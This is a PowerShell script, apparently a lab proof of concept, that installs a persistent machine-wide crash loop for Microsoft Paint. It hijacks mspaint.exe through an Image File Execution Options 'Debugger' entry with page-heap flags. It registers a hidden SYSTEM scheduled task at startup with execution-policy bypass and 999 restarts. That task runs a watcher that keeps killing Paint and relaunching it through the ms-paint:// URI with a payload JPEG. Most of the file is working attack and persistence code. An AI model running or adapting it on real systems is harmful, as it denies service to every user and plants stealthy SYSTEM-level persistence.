<#
  paint-loop-system.ps1 — machine-wide Paint crash loop, lab VM only.

  Author: Murat Mehmeti <https://github.com/infinite667>

  Modes:
    -Install   arm IFEO + SYSTEM scheduled task at startup
    -Remove    tear everything down
    -Status    show current state

  Requires: elevated PowerShell (local admin).
  Applies to: every user, survives reboot, until -Remove.
#>
param(
    [switch]$Install,
    [switch]$Remove,
    [switch]$Status,
    [string]$Payload = (Join-Path $PSScriptRoot 'c2pa-0120-01.jpg'),
    [int]$CooldownMs = 1500
)

$ErrorActionPreference = 'Stop'

$Ifeo    = 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\mspaint.exe'
$Watcher = Join-Path $env:ProgramData 'paint-loop-system\watcher.ps1'
$Task    = 'PaintLoopSystemWatcher'
$Stub    = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'

function Write-Info($m) { Write-Host "[*] $m" -ForegroundColor Cyan }
function Write-Ok($m)   { Write-Host "[+] $m" -ForegroundColor Green }
function Write-Warn($m) { Write-Host "[!] $m" -ForegroundColor Yellow }

function Test-Admin {
    $id = [Security.Principal.WindowsIdentity]::GetCurrent()
    (New-Object Security.Principal.WindowsPrincipal($id)).IsInRole(
        [Security.Principal.WindowsBuiltInRole]::Administrator)
}

if (-not (Test-Admin)) { throw 'Run elevated (IFEO + SYSTEM task need admin).' }

# ── install ────────────────────────────────────────────────────
if ($Install) {
    if (-not (Test-Path $Payload)) { throw "Payload not found: $Payload" }
    $Payload = (Resolve-Path $Payload).Path
    Write-Info "Payload: $Payload"

    # 1. Watcher script — runs forever, loops the crash, survives everything
    New-Item -Path (Split-Path $Watcher) -Force | Out-Null
    $WatcherBody = @"
`$ErrorActionPreference = 'SilentlyContinue'
`$Payload = '$Payload'
`$CooldownMs = $CooldownMs
while (`$true) {
    if (Get-Process mspaint -ErrorAction SilentlyContinue) {
        Stop-Process -Name mspaint -Force
        Start-Sleep -Milliseconds `$CooldownMs
        Start-Process "ms-paint://backgroundRemoval?isTemporaryPath=false&file=`$Payload"
    }
    Start-Sleep -Milliseconds 400
}
"@
    Set-Content -Path $Watcher -Value $WatcherBody -Encoding UTF8
    Write-Ok "Watcher written: $Watcher"

    # 2. IFEO — every mspaint.exe launch intercepted + page heap armed
    New-Item -Path $Ifeo -Force | Out-Null
    New-ItemProperty -Path $Ifeo -Name Debugger -PropertyType String `
        -Value $Stub -Force | Out-Null
    New-ItemProperty -Path $Ifeo -Name GlobalFlag -PropertyType String `
        -Value '0x02000000' -Force | Out-Null
    New-ItemProperty -Path $Ifeo -Name PageHeapFlags -PropertyType String `
        -Value '0x3' -Force | Out-Null
    Write-Ok 'IFEO armed (machine-wide, all users)'

    # 3. Scheduled task — SYSTEM principal, fires at startup, runs forever
    $action = New-ScheduledTaskAction -Execute 'powershell.exe' `
        -Argument "-NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File `"$Watcher`""
    $trigger = New-ScheduledTaskTrigger -AtStartup
    $principal = New-ScheduledTaskPrincipal -UserId 'NT AUTHORITY\SYSTEM' `
        -LogonType ServiceAccount -RunLevel Highest
    $settings = New-ScheduledTaskSettingsSet `
        -AllowStartIfOnBatteries `
        -DontStopIfGoingOnBatteries `
        -StartWhenAvailable `
        -RestartCount 999 `
        -RestartInterval (New-TimeSpan -Minutes 1)
    Register-ScheduledTask -TaskName $Task -Action $action -Trigger $trigger `
        -Principal $principal -Settings $settings -Force | Out-Null
    Write-Ok "Scheduled task registered: $Task (SYSTEM, AtStartup)"

    Start-ScheduledTask -TaskName $Task
    Write-Ok 'Loop running machine-wide. Open Paint (any user) to test.'
    return
}

# ── remove ─────────────────────────────────────────────────────
if ($Remove) {
    Unregister-ScheduledTask -TaskName $Task -Confirm:$false -ErrorAction SilentlyContinue
    Remove-Item -Path $Ifeo -Recurse -Force -ErrorAction SilentlyContinue
    Remove-Item -Path (Split-Path $Watcher) -Recurse -Force -ErrorAction SilentlyContinue
    Get-Process mspaint -ErrorAction SilentlyContinue | Stop-Process -Force
    Write-Ok 'IFEO, watcher, SYSTEM task removed.'
    return
}

# ── status ─────────────────────────────────────────────────────
if ($Status) {
    Write-Info "IFEO key: $(if (Test-Path $Ifeo) {'present'} else {'absent'})"
    if (Test-Path $Ifeo) {
        (Get-ItemProperty $Ifeo) |
            Select-Object Debugger, GlobalFlag, PageHeapFlags |
            Format-List | Out-String | Write-Host
    }
    Write-Info "Watcher: $(if (Test-Path $Watcher) {'present'} else {'absent'})"
    $t = Get-ScheduledTask -TaskName $Task -ErrorAction SilentlyContinue
    if ($t) {
        Write-Info "Task: $($t.State)  principal=$($t.Principal.UserId)  trigger=$($t.Triggers[0].CimClass.CimClassName)"
    } else {
        Write-Info 'Task: absent'
    }
    Write-Info "Paint process: $(if (Get-Process mspaint -ErrorAction SilentlyContinue) {'running'} else {'not running'})"
    return
}

Write-Host 'Usage:'
Write-Host '  .\paint-loop-system.ps1 -Install [-Payload <jpg>] [-CooldownMs 1500]'
Write-Host '  .\paint-loop-system.ps1 -Status'
Write-Host '  .\paint-loop-system.ps1 -Remove'